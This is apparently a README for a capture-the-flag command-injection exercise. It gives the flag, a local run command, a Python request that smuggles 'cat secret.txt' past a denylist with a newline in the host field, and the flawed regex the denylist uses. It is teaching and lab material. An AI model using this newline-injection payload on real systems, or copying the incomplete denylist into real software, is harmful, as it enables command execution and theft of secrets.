# Command Injection — Medium

**Category:** 06-injection
**Flag:** `FLAG{command_injection_medium_ok}`

## Objective

`; & | \`` and `$` are all blocked now. A shell has one more way to
separate commands that isn't on that list.

## Run

```bash
./run.sh   # port 14302
```

## Curl / Python

```python
import json, urllib.request
body = json.dumps({"host": "localhost\ncat secret.txt"}).encode()
req = urllib.request.Request("http://localhost:14302/api/lookup", data=body,
                              headers={"Content-Type": "application/json"}, method="POST")
print(urllib.request.urlopen(req).read().decode())
```

(a literal newline is awkward to express in a single curl `-d` string,
hence the Python snippet — the vulnerability itself needs nothing
fancier than `\n`)

## The Bug

```js
if (/[;&|`$]/.test(host)) return res.status(400)...;   // 🚨 forgets \n
```

A shell treats a newline exactly like a semicolon between two
statements. The denylist lists every metacharacter you'd think of
first and misses the one that doesn't look like a metacharacter at
all.
